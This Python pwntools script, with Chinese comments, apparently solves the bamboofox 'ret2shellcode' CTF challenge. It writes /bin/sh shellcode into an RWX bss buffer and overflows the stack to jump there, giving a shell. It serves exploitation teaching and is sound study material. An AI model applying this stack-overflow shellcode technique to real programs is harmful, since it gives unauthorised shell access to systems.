#!/usr/bin/env python3
"""
ret2shellcode — 注入 shellcode 到可执行内存区域
================================================
程序：bamboofox 提供的 ret2shellcode（32 位 i386 ELF）

漏洞：main() 中 gets() 导致栈溢出；strncpy 将输入复制到 bss 段的 buf2。
利用：
  1. 将 shellcode 写入 buf2（bss 段，程序中被设置为 RWX）
  2. 溢出覆盖返回地址 → 跳转到 buf2 执行 shellcode

保护状态（checksec 结果）：
  Arch:    i386-32-little
  RELRO:   Partial RELRO
  Stack:   No canary found
  NX:      NX disabled       ← 关键：NX 未启用
  PIE:     No PIE
  RWX:     Has RWX segments  ← 关键：存在可读可写可执行段

说明：
  ret2shellcode 与 ret2text 的本质区别：
    - ret2text 利用程序中已有的代码，不需要执行数据
    - ret2shellcode 将新代码（shellcode）写入内存后执行
  这要求目标内存区域同时具有写权限和执行权限（违反 W^X 原则）。

  在新版内核（>= 5.x）中，程序通常不再有 RWX 段，ret2shellcode 更难直接利用。
  本题在旧版内核（Ubuntu 18.04）下有效。

注意事项：
  - buf2 位于 bss 段：0x0804a080
  - 由 strncpy(buf2, v4, 0x64) 复制栈上输入，最多 100 字节
  - shellcode 长度不能超过 100 字节
"""

from pwn import *

BINARY = './binaries/ret2shellcode'

def exploit(debug=False):
    elf = ELF(BINARY)
    context.arch = 'i386'
    context.os = 'linux'

    p = process(BINARY)

    # buf2 在 bss 段的地址（从 IDA/readelf 获得）
    buf2_addr = 0x0804a080

    # 生成 32 位 Linux /bin/sh shellcode（pwntools 内置）
    shellcode = asm(shellcraft.sh())
    log.info(f"shellcode length: {len(shellcode)} bytes")
    assert len(shellcode) <= 100, "shellcode too large for strncpy limit"

    # 偏移与 ret2text 相同：buf 距 ebp 0x6c，+4 越过 saved EBP
    offset = 0x6c + 4

    # payload 布局：
    #   [shellcode + padding 到 offset] [buf2 地址作为返回地址]
    payload = shellcode.ljust(offset, b'A') + p32(buf2_addr)

    log.info(f"buf2 addr: {hex(buf2_addr)}")
    log.info(f"payload length: {len(payload)}")

    p.recvuntil(b'No system for you this time !!!')
    p.sendline(payload)
    p.interactive()

if __name__ == '__main__':
    exploit()
